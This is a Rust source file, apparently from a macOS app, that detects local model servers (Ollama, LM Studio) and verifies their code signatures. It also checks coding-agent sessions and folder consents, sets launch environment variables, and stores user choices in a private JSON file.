async fn detect_at(client: &reqwest::Client, server: LocalServer, base: &str) -> Detected {
    let Ok(mut resp) = client.get(format!("{base}/models")).send().await else {
        return Detected::down(server);
    };
    if !resp.status().is_success() {
        return Detected::down(server);
    }
    let mut body = Vec::new();
    loop {
        match resp.chunk().await {
            Ok(Some(chunk)) if body.len() + chunk.len() <= MAX_LIST_BYTES => body.extend_from_slice(&chunk),
            Ok(None) => break,
            Ok(Some(_)) | Err(_) => return Detected::down(server),
        }
    }
    let Some(models) = parse_models(&body) else {
        return Detected::down(server);
    };
    let models = match server {
        LocalServer::Ollama => drop_remote(client, base, models).await,
        LocalServer::LmStudio => models,
    };
    Detected {
        server,
        running: true,
        models,
        refused: None,
    }
}

/// A response body, at most [`MAX_LIST_BYTES`]; `None` past that or on error.
async fn read_capped(mut resp: reqwest::Response) -> Option<Vec<u8>> {
    let mut body = Vec::new();
    loop {
        match resp.chunk().await {
            Ok(Some(chunk)) if body.len() + chunk.len() <= MAX_LIST_BYTES => body.extend_from_slice(&chunk),
            Ok(None) => return Some(body),
            Ok(Some(_)) | Err(_) => return None,
        }
    }
}

/// Ollama lists its cloud models beside the local ones but runs them on
/// ollama.com, so a job's folder would leave the Mac. Drop them: by their
/// `-cloud` tag, and by what `POST /api/show` says (`remote_host` or
/// `remote_model`). A model whose `/api/show` can't be read is dropped too.
/// Answers are remembered for the app run (a tag's home doesn't move).
async fn drop_remote(client: &reqwest::Client, base: &str, models: Vec<String>) -> Vec<String> {
    static REMOTE: OnceLock<std::sync::Mutex<HashMap<String, bool>>> = OnceLock::new();
    let known = REMOTE.get_or_init(Default::default);
    let root = base.strip_suffix("/v1").unwrap_or(base).to_string();
    let mut asks = tokio::task::JoinSet::new();
    for (i, id) in models.iter().enumerate() {
        if id.ends_with(OLLAMA_CLOUD_SUFFIX) {
            continue;
        }
        let key = format!("{root} {id}");
        if let Some(remote) = known.lock().unwrap().get(&key).copied() {
            asks.spawn(async move { (i, Some(remote)) });
            continue;
        }
        let (client, url, id) = (client.clone(), format!("{root}/api/show"), id.clone());
        asks.spawn(async move {
            let remote = async {
                let resp = client.post(url).json(&serde_json::json!({ "model": id })).send().await.ok()?;
                if !resp.status().is_success() {
                    return None;
                }
                let v: Value = serde_json::from_slice(&read_capped(resp).await?).ok()?;
                Some(v.get("remote_host").is_some() || v.get("remote_model").is_some())
            }
            .await;
            (i, remote)
        });
    }
    let mut local = vec![false; models.len()];
    while let Some(Ok((i, remote))) = asks.join_next().await {
        if let Some(remote) = remote {
            known.lock().unwrap().insert(format!("{root} {}", models[i]), remote);
            local[i] = !remote;
        }
    }
    models.into_iter().zip(local).filter(|(_, l)| *l).map(|(m, _)| m).collect()
}

/// Both servers, at once.
pub async fn detect_all() -> Vec<Detected> {
    let Some(client) = detect_client() else {
        return LocalServer::ALL.into_iter().map(Detected::down).collect();
    };
    let (ollama, lmstudio) = tokio::join!(
        detect_checked(client, LocalServer::Ollama),
        detect_checked(client, LocalServer::LmStudio),
    );
    vec![ollama, lmstudio]
}

/// One server, as [`detect_all`] looks at it (a start of its app waits on this).
pub(super) async fn detect_checked_one(server: LocalServer) -> Detected {
    match detect_client() {
        Some(client) => detect_checked(client, server).await,
        None => Detected::down(server),
    }
}

/// [`detect_at`] on the server's own port, counted as running only when the
/// process listening there is its maker's ([`check_listener_on`]): anything
/// on this Mac (another user's process, a sandboxed app) could take a free
/// loopback port first, and a job's folder would go to it.
async fn detect_checked(client: &reqwest::Client, server: LocalServer) -> Detected {
    let found = detect_at(client, server, server.base_url()).await;
    if !found.running {
        return found;
    }
    match check_listener_on(server.port(), server.requirement()).await {
        Ok(()) => {
            note_listener(server, None);
            found
        }
        Err(refused) => {
            note_listener(server, Some(&refused.why));
            Detected {
                refused: Some(refused.note),
                ..Detected::down(server)
            }
        }
    }
}

/// Why what answers on a server's port isn't used: a few words for the
/// tray's Model menu, and all of it for the app log. A Homebrew or Docker
/// build of Ollama is the usual one: it isn't signed by its maker.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct Refused {
    pub note: &'static str,
    pub why: String,
}

/// [`Refused::note`]s.
pub const NOT_SIGNED: &str = "Not Its Signed App";
pub const NOT_YOURS: &str = "Another User Holds Its Port";
pub const UNCHECKED: &str = "Couldn't Be Checked";
/// Outside macOS ([`check_listener_on`]'s stub): add it by address instead.
#[cfg_attr(target_os = "macos", allow(dead_code))]
pub const ADD_IN_SETTINGS: &str = "Add It in Settings";

/// The app log says when a server's port is refused, once per reason.
fn note_listener(server: LocalServer, refused: Option<&str>) {
    static LAST: std::sync::Mutex<Vec<(LocalServer, String)>> = std::sync::Mutex::new(Vec::new());
    let Ok(mut last) = LAST.lock() else { return };
    let said = last.iter().find(|(s, _)| *s == server).map(|(_, why)| why.clone());
    if said.as_deref() == refused {
        return;
    }
    last.retain(|(s, _)| *s != server);
    if let Some(why) = refused {
        crate::log_to_file(&format!(
            "[local-agent] not using what answers on {}'s port: {why}",
            server.name()
        ));
        last.push((server, why.to_string()));
    }
}

/// `lsof` or `codesign`, at most this long.
const LISTENER_CHECK_TIMEOUT: Duration = Duration::from_secs(3);

/// The pids in `lsof -F p` output (its `p<pid>` lines).
pub fn lsof_pids(out: &str) -> Vec<i32> {
    let mut pids: Vec<i32> = out
        .lines()
        .filter_map(|l| l.strip_prefix('p'))
        .filter_map(|p| p.parse().ok())
        .filter(|p| *p > 0)
        .collect();
    pids.sort_unstable();
    pids.dedup();
    pids
}

/// A system tool, with a clean environment: whether it exited 0, and its
/// stdout.
pub(super) async fn run_tool(program: &str, args: &[&str]) -> Result<(bool, String), String> {
    let mut cmd = tokio::process::Command::new(program);
    cmd.no_console();
    cmd.args(args)
        .env_clear()
        .env("PATH", "/usr/bin:/bin:/usr/sbin:/sbin")
        .env("LANG", "en_US.UTF-8")
        .stdin(std::process::Stdio::null())
        .stdout(std::process::Stdio::piped())
        .stderr(std::process::Stdio::null())
        .kill_on_drop(true);
    match tokio::time::timeout(LISTENER_CHECK_TIMEOUT, cmd.output()).await {
        Err(_) => Err(format!("{program} took over {LISTENER_CHECK_TIMEOUT:?}")),
        Ok(Err(e)) => Err(format!("{program} couldn't run: {e}")),
        Ok(Ok(out)) => Ok((out.status.success(), String::from_utf8_lossy(&out.stdout).into_owned())),
    }
}

/// Whatever listens on TCP `port` (on any address) runs code that meets
/// `requirement`: `lsof` lists this user's listening processes (it sees no
/// other user's), and `codesign` checks each one's running code. Something
/// answered there, so none listed means another user's or the system's
/// process holds the port: refused, as is any listener that doesn't meet it.
pub async fn check_listener_on(port: u16, requirement: &str) -> Result<(), Refused> {
    // STUB for Windows (and any system but macOS), models-and-jobs phase 2:
    // no Authenticode check of the listener yet. What answers on a fixed
    // port is never used on its own there; the person adds it by address in
    // Settings (with a yes on this computer), and it counts as "Added by you".
    #[cfg(not(target_os = "macos"))]
    {
        let _ = requirement;
        return Err(Refused {
            note: ADD_IN_SETTINGS,
            why: format!("the process on port {port} can't be checked on this system; add it in Settings › Models"),
        });
    }
    #[allow(unreachable_code)]
    let refused = |note, why: String| Refused { note, why };
    let on = format!("-iTCP:{port}");
    // lsof exits 1 when it lists nothing.
    let (_, listed) = run_tool("/usr/sbin/lsof", &["-nP", &on, "-sTCP:LISTEN", "-Fp"])
        .await
        .map_err(|e| refused(UNCHECKED, e))?;
    let pids = lsof_pids(&listed);
    if pids.is_empty() {
        return Err(refused(
            NOT_YOURS,
            format!("no process of this user's listens on port {port} (another user's or the system's does)"),
        ));
    }
    let literal = format!("={requirement}");
    for pid in pids {
        let (signed, _) = run_tool("/usr/bin/codesign", &["--verify", "-R", &literal, &pid.to_string()])
            .await
            .map_err(|e| refused(UNCHECKED, e))?;
        if !signed {
            return Err(refused(
                NOT_SIGNED,
                format!(
                    "process {pid}, listening on port {port}, isn't signed by the app's maker (a Homebrew or Docker \
                     build isn't used)"
                ),
            ));
        }
    }
    Ok(())
}

/// How a start looks for the servers ([`detect_all`]; tests swap it).
pub type Detector = Arc<dyn Fn() -> Pin<Box<dyn Future<Output = Vec<Detected>> + Send>> + Send + Sync>;

fn real_detector() -> Detector {
    Arc::new(|| Box::pin(detect_all()))
}

/// A start on an added server's `model` may go ahead: the server is still
/// one the person added, its name still resolves to private addresses only,
/// and it lists the model right now. The launch gets the address checked
/// here. The `Err` is for the app log.
pub(crate) async fn added_serves(url: &str, model: &str) -> Result<(String, super::servers::Flavor), String> {
    let resolved = resolve_added(url).await?;
    added_serves_at(&resolved, model).await
}

/// An added server's address, checked for its shape and resolved (private
/// addresses only), pinned to the address checked.
pub(crate) async fn resolve_added(url: &str) -> Result<super::servers::ResolvedServer, String> {
    let checked = super::servers::check_url(url)?;
    super::servers::resolve_private(&checked).await
}

/// [`added_serves`] on an address resolved already (no second lookup, so it
/// can't answer differently from the one checked).
pub(crate) async fn added_serves_at(resolved: &super::servers::ResolvedServer, model: &str) -> Result<(String, super::servers::Flavor), String> {
    let found = super::servers::probe(resolved).await?;
    if !found.models.iter().any(|m| m == model) {
        return Err(format!("{} no longer lists {model}", resolved.url.url));
    }
    Ok((resolved.base(), found.kind))
}

/// A start on `model` may go ahead: its server lists it right now. The
/// `Err` is for the app log; the page gets [`LOCAL_DOWN`].
pub fn served(found: &[Detected], server: LocalServer, model: &str) -> Result<(), String> {
    match found.iter().find(|d| d.server == server) {
        Some(d) if d.serves(model) => Ok(()),
        Some(d) if d.running => Err(format!("{} no longer lists {model}", server.name())),
        _ => Err(format!("{} isn't running (the model is {model})", server.name())),
    }
}

/// The first executable `cli` on `path` (absolute entries only), as the
/// person's login shell would find it.
pub fn find_cli(path: &str, cli: &str) -> Option<PathBuf> {
    path.split(':')
        .filter(|d| d.starts_with('/'))
        .map(|d| Path::new(d).join(cli))
        .find(|p| is_executable(p))
}

/// Folders of HOME where coding agents' own installers and npm put their
/// command, which a login shell's PATH can lack (an installer that added it
/// to a shell file the probe doesn't read): `~/.local/bin` (Claude Code's and
/// GitHub Copilot's installers) and `~/.npm-global/bin` (npm's usual global
/// prefix of one's own).
pub const USER_BIN_DIRS: &[&str] = &[".local/bin", ".npm-global/bin"];

/// A coding agent's `cli`: on `path` first, else in one of [`USER_BIN_DIRS`] of `home`.
pub fn find_worker_cli(path: &str, home: &str, cli: &str) -> Option<PathBuf> {
    find_cli(path, cli).or_else(|| {
        if !home.starts_with('/') {
            return None;
        }
        USER_BIN_DIRS.iter().map(|d| Path::new(home).join(d).join(cli)).find(|p| is_executable(p))
    })
}

/// A start or resume names the model mode the server recorded for its session
/// (`localModel`, from the claim). A job keeps that mode: if this Mac has
/// switched since (a job parked on the relay, then a local model chosen), it
/// is refused, never moved over silently, so the server's record (which
/// narrows the Native Intelligence tools for a local model) is always the mode it runs on.
/// Absent (an older web): this Mac's mode, as before.
pub fn check_mode(recorded: Option<bool>, model: &ModelChoice) -> Result<(), String> {
    match recorded {
        Some(false) if !model.is_relay() => Err(MODE_NOW_LOCAL.into()),
        Some(true) if model.is_relay() => Err(MODE_NOW_RELAY.into()),
        _ => Ok(()),
    }
}

/// A worker's session id, as the adapter accepts one from its agent: 1 to
/// [`MAX_WORKER_SESSION`] of `[A-Za-z0-9._:-]`, starting with a letter or a
/// digit (so never a flag). It travels in JSON only, never on a command line.
pub fn is_worker_session(id: &str) -> bool {
    let b = id.as_bytes();
    !b.is_empty()
        && b.len() <= MAX_WORKER_SESSION
        && b[0].is_ascii_alphanumeric()
        && b.iter().all(|c| c.is_ascii_alphanumeric() || b"._:-".contains(c))
}

/// A worker job resumes only on the session this Mac recorded for it, and
/// only if that is a worker session ([`is_worker_session`]). `asked` is the
/// server's id (`local_agent_start`'s `resume`), `recorded` Rust's own.
pub fn check_worker_resume(asked: Option<&str>, recorded: Option<&str>) -> Result<(), String> {
    if recorded.is_some_and(|r| !is_worker_session(r)) {
        return Err(BAD_SESSION.into());
    }
    match asked {
        Some(a) if !is_worker_session(a) || recorded != Some(a) => Err(FOREIGN_SESSION.into()),
        _ => Ok(()),
    }
}

/// A start naming a worker (by id) for a job that already runs on another
/// (or on eve). `label` names a recorded worker, when it is known.
pub fn check_same_worker(
    recorded: Option<&str>,
    asked: Option<&str>,
    label: impl Fn(&str) -> Option<String>,
) -> Result<(), String> {
    match asked {
        Some(w) if recorded != Some(w) => Err(match recorded {
            Some(r) => format!(
                "this job runs on {}",
                label(r).unwrap_or_else(|| "another coding agent".into())
            ),
            None => "this job runs on Native Intelligence's agent".into(),
        }),
        _ => Ok(()),
    }
}

/// The actor's check that the worker the handler looked up (`found`) is
/// still the job's (`id`: the one it keeps, else the one the start names).
/// Anything else changed in between: refused, never launched on a guess.
pub fn same_worker(id: Option<&str>, found: Option<Worker>) -> Result<Option<Worker>, String> {
    match (id, found) {
        (None, None) => Ok(None),
        (Some(id), Some(w)) if w.id == id => Ok(Some(w)),
        _ => Err(CHANGED.into()),
    }
}

/// One launch's worker: the bundle's adapter and the person's CLI.
#[derive(Debug, Clone, PartialEq)]
pub struct WorkerRun {
    pub worker: Worker,
    pub adapter: PathBuf,
    pub bin: String,
    /// The fence markers' folder, as `LOCAL_AGENT_FENCE_DIR`: filled in by
    /// the actor at launch, once it has made the markers ([`super::fence`]).
    pub fence_dir: String,
    /// Our own listeners' loopback ports at launch, as
    /// `LOCAL_AGENT_CLOSED_PORTS` (comma-separated, maybe empty), for the
    /// fence to deny: filled in by the actor ([`super::Actor::closed_ports`]).
    /// Ports opened later aren't in it; each listener's own secret is the
    /// first line.
    pub closed_ports: Vec<u16>,
    /// The workspace tools list this launch got from the server, as
    /// `LOCAL_AGENT_TOOLS_FILE` (board step 4, [`super::workspace_tools`]):
    /// filled in by the actor at launch; none, no variable.
    pub tools_file: Option<String>,
    /// The model and effort the job was started on (721), checked against
    /// the registry ([`check_model_choice`]), as `LOCAL_AGENT_WORKER_MODEL`
    /// and `LOCAL_AGENT_WORKER_EFFORT`; none, no variable (the CLI's defaults).
    pub model: Option<String>,
    pub effort: Option<String>,
    /// A background job (phase 5): `LOCAL_AGENT_RESTRICTED=1`, the adapter's
    /// restricted mode (Native Intelligence's tools only; no shell, files,
    /// web, sub-agents, other MCP servers or skills of its own).
    pub restricted: bool,
}

/// What a launch runs on beyond eve's defaults: the Mac's model choice and
/// the job's worker. Checked in the command handler, re-checked at launch.
#[derive(Debug, Clone, Default, PartialEq)]
pub struct RunSpec {
    pub model: ModelChoice,
    pub worker: Option<WorkerRun>,
    /// For [`ModelChoice::Added`]: the server as checked for this launch,
    /// its base URL on the address it resolved to (never the name) and its
    /// kind. None otherwise.
    pub local: Option<(String, super::servers::Flavor)>,
}

/// The relay's variables in [`super::config::launcher_env`].
const RELAY_URL: &str = "LOCAL_AGENT_MODEL_BASE_URL";
const RELAY_TOKEN: &str = "LOCAL_AGENT_MODEL_TOKEN";
const DEV_KEY: &str = "LOCAL_AGENT_DEV_ENV_FILE";

impl RunSpec {
    /// The script `<node>` runs: the worker's adapter, else eve's launcher.
    pub fn entry(&self, launch: &LaunchConfig) -> PathBuf {
        self.worker
            .as_ref()
            .map_or_else(|| launch.launcher.clone(), |w| w.adapter.clone())
    }

    /// Make [`super::config::launcher_env`]'s list this run's, failing
    /// closed: a local model gets no relay URL and no dev key (the session
    /// token stays, for C1's tool routes, with the app's origin); a worker
    /// gets none of the relay's variables, only its own four (five with a
    /// tools list).
    pub fn apply(&self, env: &mut Vec<(String, String)>, launch: &LaunchConfig) {
        let closed = self.worker.as_ref().map_or_else(String::new, |w| {
            w.closed_ports.iter().map(u16::to_string).collect::<Vec<_>>().join(",")
        });
        let mut add: Vec<(&str, &str)> = Vec::new();
        match (&self.worker, &self.model) {
            (Some(w), _) => {
                env.retain(|(k, _)| ![RELAY_URL, RELAY_TOKEN, DEV_KEY].contains(&k.as_str()));
                add.push(("LOCAL_AGENT_WORKER", &w.worker.id));
                add.push(("LOCAL_AGENT_WORKER_BIN", &w.bin));
                add.push(("LOCAL_AGENT_FENCE_DIR", &w.fence_dir));
                add.push(("LOCAL_AGENT_CLOSED_PORTS", closed.as_str()));
                if let Some(file) = &w.tools_file {
                    add.push(("LOCAL_AGENT_TOOLS_FILE", file));
                }
                if let Some(model) = &w.model {
                    add.push(("LOCAL_AGENT_WORKER_MODEL", model));
                }
                if let Some(effort) = &w.effort {
                    add.push(("LOCAL_AGENT_WORKER_EFFORT", effort));
                }
                if w.restricted {
                    add.push(("LOCAL_AGENT_RESTRICTED", "1"));
                }
            }
            (None, ModelChoice::Local { server, model }) => {
                env.retain(|(k, _)| ![RELAY_URL, DEV_KEY].contains(&k.as_str()));
                let origin = launch
                    .model_base_url
                    .strip_suffix(MODEL_RELAY_PATH)
                    .unwrap_or(&launch.model_base_url);
                add.push(("LOCAL_AGENT_API_ORIGIN", origin));
                add.push(("LOCAL_AGENT_LOCAL_MODEL_BASE_URL", server.base_url()));
                add.push(("LOCAL_AGENT_LOCAL_MODEL_ID", model));
                add.push(("LOCAL_AGENT_LOCAL_MODEL_SERVER", server.as_str()));
            }
            (None, ModelChoice::Added { model, .. }) => {
                env.retain(|(k, _)| ![RELAY_URL, DEV_KEY].contains(&k.as_str()));
                let origin = launch
                    .model_base_url
                    .strip_suffix(MODEL_RELAY_PATH)
                    .unwrap_or(&launch.model_base_url);
                add.push(("LOCAL_AGENT_API_ORIGIN", origin));
                // Unchecked for this launch: no base URL, and the launcher refuses to start.
                if let Some((base, kind)) = &self.local {
                    add.push(("LOCAL_AGENT_LOCAL_MODEL_BASE_URL", base));
                    add.push(("LOCAL_AGENT_LOCAL_MODEL_SERVER", kind.as_str()));
                }
                add.push(("LOCAL_AGENT_LOCAL_MODEL_ID", model));
            }
            (None, ModelChoice::Relay) => {}
        }
        env.extend(add.into_iter().map(|(k, v)| (k.to_string(), v.to_string())));
    }

    /// For the app log's "run" line.
    pub fn describe(&self, has_token: bool) -> String {
        match (&self.worker, &self.model) {
            (Some(w), _) => format!("{} at {}", w.worker.label, w.bin),
            (None, ModelChoice::Local { .. } | ModelChoice::Added { .. }) => format!("local model {}", self.model.label()),
            (None, ModelChoice::Relay) if has_token => "model relay".into(),
            (None, ModelChoice::Relay) => "dev model key".into(),
        }
    }
}

/// model.json: the choice and the person's yeses.
#[derive(Debug, Clone, Default, PartialEq, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
struct Stored {
    #[serde(default, skip_serializing_if = "Option::is_none")]
    model: Option<Value>,
    /// The tray's per-agent ticks of the builds before 2026-12-09. Never
    /// read: an agent installed here is available without one. Kept as it
    /// is, so an older build that shares this file still finds its ticks.
    #[serde(default, rename = "allowedWorkers", skip_serializing_if = "Vec::is_empty")]
    legacy_allowed_workers: Vec<Value>,
    /// The folders the person said yes to, per worker
    /// (`{"worker": "<id>", "folder": "<realpath>"}`; [`remembered_yes`]).
    /// Raw JSON: an entry of another shape is kept as it is and grants
    /// nothing.
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    worker_folders: Vec<Value>,
    /// The model servers the person added by address, with their yes here
    /// ([`super::servers::AddedServer`], models-and-jobs phase 2). Raw JSON,
    /// as `workerFolders`: an entry of another shape is kept and is none.
    /// A file without it (every one before phase 2) reads as none.
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    servers: Vec<Value>,
    /// The coding agents the person said yes to for background jobs on this
    /// computer (models-and-jobs phase 5), by registry id: written by Rust
    /// only, after their yes in a native confirm ([`super::prompts::background_prompt`])
    /// and a test message the agent answered. Removing the agent in Settings,
    /// or switching Local Agents off, clears its entry.
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    background_agents: Vec<String>,
    /// The model servers whose models background jobs and conversations may
    /// use, one per job ("Built: local models found for you, one per job"),
    /// by id: `ollama`, `lmstudio`, or an added server's URL. Written by Rust
    /// only, after the person's yes in a native confirm; taken back in the
    /// menu bar or from Settings with no confirm. The chosen model's server
    /// is NOT a yes for its other models (the chosen model itself needs
    /// none). A file without it (every one before) reads as none.
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    allowed_servers: Vec<String>,
}

/// A well-formed remembered yes: (worker id, folder realpath). Anything else
/// in `workerFolders` (a hand edit, a newer build's entry) is none.
fn remembered_yes(entry: &Value) -> Option<(&str, &str)> {
    let worker = entry.get("worker")?.as_str()?;
    let folder = entry.get("folder")?.as_str()?;
    let path = Path::new(folder);
    // Absolute, and exactly as written: no `.`, `..`, doubled or trailing `/`.
    let plain = path.is_absolute()
        && !folder.contains('\0')
        && path
            .components()
            .all(|c| matches!(c, std::path::Component::RootDir | std::path::Component::Normal(_)))
        && path.components().collect::<PathBuf>().as_os_str() == path.as_os_str();
    (is_worker_id(worker) && plain).then_some((worker, folder))
}

impl Stored {
    /// Missing: nothing chosen. Unreadable: the choice can't be read
    /// (launches are refused until the person picks again) and no yes is
    /// remembered.
    fn load(path: &Path) -> Stored {
        match std::fs::read(path) {
            Err(e) if e.kind() == std::io::ErrorKind::NotFound => Stored::default(),
            Ok(bytes) => serde_json::from_slice(&bytes).unwrap_or_else(|e| {
                crate::log_to_file(&format!("[local-agent] {} does not parse ({e})", path.display()));
                Stored::unreadable()
            }),
            Err(e) => {
                crate::log_to_file(&format!("[local-agent] {} can't be read ({e})", path.display()));
                Stored::unreadable()
            }
        }
    }

    fn unreadable() -> Stored {
        Stored {
            model: Some(Value::String("unreadable".into())),
            legacy_allowed_workers: Vec::new(),
            worker_folders: Vec::new(),
            servers: Vec::new(),
            background_agents: Vec::new(),
            allowed_servers: Vec::new(),
        }
    }

    /// Atomically, owner-only.
    fn save(&self, path: &Path) -> std::io::Result<()> {
        let dir = path.parent().ok_or_else(|| std::io::Error::other("no parent"))?;
        create_private_dir(dir)?;
        let tmp = path.with_extension("json.tmp");
        {
            let mut opts = std::fs::OpenOptions::new();
            opts.write(true).create(true).truncate(true);
            #[cfg(unix)]
            {
                use std::os::unix::fs::OpenOptionsExt;
                opts.mode(0o600);
            }
            let mut f = opts.open(&tmp)?;
            f.write_all(&serde_json::to_vec_pretty(self).map_err(std::io::Error::other)?)?;
            f.sync_all()?;
        }
        std::fs::rename(&tmp, path)
    }

    /// The person said yes to `id` for background jobs here.
    fn background(&self, id: &str) -> bool {
        self.background_agents.iter().any(|w| w == id)
    }

    /// Every yes for `id` taken back: its folders and its background yes.
    fn forget(&mut self, id: &str) {
        self.worker_folders
            .retain(|e| e.get("worker").and_then(Value::as_str) != Some(id));
        self.background_agents.retain(|w| w != id);
    }

    /// The added servers model.json holds in their own shape.
    pub(super) fn added(&self) -> Vec<super::servers::AddedServer> {
        self.servers.iter().filter_map(super::servers::AddedServer::from_stored).collect()
    }

    /// The person said yes to `worker` in `folder` (a realpath), exactly.
    fn remembers(&self, worker: &str, folder: &str) -> bool {
        self.worker_folders
            .iter()
            .filter_map(remembered_yes)
            .any(|(w, f)| w == worker && f == folder)
    }
}

/// What the watcher found: the bundle's capabilities, the servers (when the
/// bundle runs local models), its coding agents' registry (when the bundle
/// has everything a worker needs) and the ids of those whose CLI is on the
/// login shell's PATH (when it runs workers).
#[derive(Debug, Clone, Default, PartialEq)]
pub struct Found {
    pub caps: Caps,
    pub servers: Option<Vec<Detected>>,
    pub registry: Option<Registry>,
    pub clis: Vec<String>,
}

/// A coding agent a start may name right now (`local_agent_status`'s
/// `workers`): in the bundle's registry, its CLI found on this computer.
/// `takesModel` (721): a start may name a model and an effort from its
/// lists (its registry's); absent when it lists none.
#[derive(Debug, Clone, Default, PartialEq, Eq, Serialize)]
#[serde(rename_all = "camelCase")]
pub struct WorkerOffer {
    pub id: String,
    pub label: String,
    #[serde(skip_serializing_if = "std::ops::Not::not")]
    pub takes_model: bool,
    #[serde(skip_serializing_if = "Vec::is_empty")]
    pub models: Vec<WorkerModel>,
    #[serde(skip_serializing_if = "Vec::is_empty")]
    pub efforts: Vec<String>,
}

/// The actor's L4 state ([`Actor`]'s `l4`).
pub(super) struct L4 {
    stored: Stored,
    found: Found,
    /// Whether the watcher (or a start) has looked yet this app run.
    looked: bool,
    /// [`L4View`], recomputed when any of the above changes.
    view: L4View,
    /// Runs the command handler checked, for the launch to re-check.
    checked: HashMap<String, RunSpec>,
    detect: Detector,
    /// The background setup under way, its confirm or its checks (one at a
    /// time), and the token of the next one.
    setup: Option<SetupUnderWay>,
    setup_seq: u64,
    /// Agents whose setup the person said no to (or didn't answer), and
    /// when: not asked about again for [`super::Timing::worker_backoff`].
    refused_background: HashMap<String, std::time::Instant>,
    /// Setup checks running now, by their run's id: stopped with Local
    /// Agents, with their agent's removal, and at quit.
    checks: HashMap<String, CheckLive>,
    /// Bumped whenever a yes is taken back (an agent removed, Local Agents
    /// switched off): a setup that began before keeps nothing.
    revoked: u64,
    /// Tests: the setup checks' stand-in ([`super::setup::FakeProbe`]);
    /// none in the app.
    fake_probe: Option<super::setup::FakeProbe>,
    /// The local-model confirm is up (one at a time).
    asking_local_model: bool,
}

impl Default for L4 {
    fn default() -> Self {
        L4 {
            stored: Stored::default(),
            found: Found::default(),
            looked: false,
            view: L4View::default(),
            checked: HashMap::new(),
            detect: real_detector(),
            setup: None,
            setup_seq: 0,
            refused_background: HashMap::new(),
            checks: HashMap::new(),
            revoked: 0,
            fake_probe: None,
            asking_local_model: false,
        }
    }
}

impl L4 {
    fn choice(&self) -> Result<ModelChoice, String> {
        ModelChoice::from_stored(self.stored.model.as_ref())
    }

    fn refresh_view(&mut self) {
        let choice = self.choice().ok();
        let chosen = match &choice {
            Some(ModelChoice::Local { server, model }) => Some((*server, model.clone())),
            _ => None,
        };
        let servers = self.looked.then(|| {
            self.found
                .servers
                .iter()
                .flatten()
                .map(|d| {
                    let mut models: Vec<String> = d.models.iter().take(MENU_MODELS).cloned().collect();
                    if let Some((_, m)) = chosen
                        .as_ref()
                        .filter(|(s, m)| *s == d.server && d.models.contains(m) && !models.contains(m))
                    {
                        models.push(m.clone());
                    }
                    Detected { models, ..d.clone() }
                })
                .collect()
        });
        self.view = L4View {
            choice,
            servers,
            local_model: self.found.caps.local_model,
            allowed_servers: self.stored.allowed_servers.clone(),
        };
    }

    /// What a start may name right now, as far as Rust last looked: a
    /// bundle that runs workers, and of its registry the agents installed on
    /// this computer (each is available with nothing to tick, 2026-12-09). A
    /// start still checks it all again. Offered on a local
    /// model too (2026-12-08): a background job, which is given no folder
    /// of this computer's, runs there; a job in a folder is still refused at
    /// its start ([`LocalAgentService::plan_run`]), with the reason.
    fn offered(&self) -> Vec<WorkerOffer> {
        if !self.found.caps.workers || self.choice().is_err() {
            return Vec::new();
        }
        self.found
            .registry
            .as_ref()
            .map(Registry::workers)
            .unwrap_or_default()
            .iter()
            .filter(|w| self.found.clis.contains(&w.id))
            .map(|w| WorkerOffer {
                id: w.id.clone(),
                label: w.label.clone(),
                takes_model: !w.models.is_empty() || !w.efforts.is_empty(),
                models: w.models.clone(),
                efforts: w.efforts.clone(),
            })
            .collect()
    }

    /// `id` may be set up for background jobs: a bundle that runs workers,
    /// whose registry lists it with `backgroundJobs`. Its label. Whether it is installed is looked at by the
    /// setup itself, then and there.
    fn background_eligible(&self, id: &str) -> Result<String, String> {
        if !self.found.caps.workers {
            return Err(NO_WORKERS.into());
        }
        let entry = self.found.registry.as_ref().and_then(|r| r.get(id));
        match entry.filter(|w| w.background_jobs) {
            Some(w) => Ok(w.label.clone()),
            None => Err(cant_run_background(id, entry.map(|w| w.label.as_str()))),
        }
    }

    /// `local_agent_status`'s `backgroundAgents` (phase 5): the agents the
    /// person said yes to for background jobs here, that its registry marks
    /// `backgroundJobs` and that a start may name now ([`L4::offered`]).
    fn background_agents(&self) -> Vec<String> {
        self.offered()
            .into_iter()
            .filter(|o| self.background_capable(&o.id) && self.stored.background(&o.id))
            .map(|o| o.id)
            .collect()
    }

    /// The bundle's registry marks `id` as one that runs background jobs.
    fn background_capable(&self, id: &str) -> bool {
        self.found.registry.as_ref().and_then(|r| r.get(id)).is_some_and(|w| w.background_jobs)
    }

}

/// Phase 5: a background start refused for want of the person's background
/// yes (or its worker): the page shows it as such and never asks at run time.
pub const BACKGROUND_NOT_ALLOWED: &str = "BACKGROUND_NOT_ALLOWED:";
/// `local_agent_start`'s `grantId` for a background job: never a grant.
pub const BACKGROUND_GRANT: &str = "background";
/// A worker whose registry entry doesn't run background jobs (or isn't there).
fn cant_run_background(id: &str, label: Option<&str>) -> String {
    format!("{} can\u{2019}t run background jobs in this version of Native Intelligence.", label.unwrap_or(id))
}

/// A refusal of a background start, with its prefix.
fn not_allowed(why: &str) -> String {
    format!("{BACKGROUND_NOT_ALLOWED} {why}")
}

/// At most this many models per server in `local_models_list`.
const LIST_MODELS: usize = 50;

/// `local_models_list`'s answer.
#[derive(Debug, Clone, PartialEq, Eq, Serialize)]
#[serde(rename_all = "camelCase")]
pub struct LocalModelsList {
    /// The agent bundle runs a model on this computer.
    pub can_run_local: bool,
    pub servers: Vec<LocalModelServer>,
    /// `{}`: Native Intelligence's models; `server` (`ollama`, `lmstudio`, or
    /// an added server's URL) and `model`: that model. Null: model.json holds
    /// a choice this build can't read.
    pub chosen: Option<LocalChosen>,
}

#[derive(Debug, Clone, PartialEq, Eq, Serialize)]
#[serde(rename_all = "camelCase")]
pub struct LocalModelServer {
    /// `ollama`, `lmstudio`, or an added server's URL.
    pub id: String,
    pub name: String,
    pub url: String,
    pub kind: String,
    pub running: bool,
    pub models: Vec<String>,
    pub added_by_you: bool,
    /// On this computer: a fixed-port server, or an added one whose every
    /// address is loopback. Only such a server answers a background job's
    /// model calls (`local_models_call`); one elsewhere on the network is for
    /// the agent on this computer only. False when its name didn't resolve.
    pub on_this_computer: bool,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub refused: Option<String>,
    /// Its app is installed here (Ollama and LM Studio only). With
    /// `running: false`: installed, not running.
    pub installed: bool,
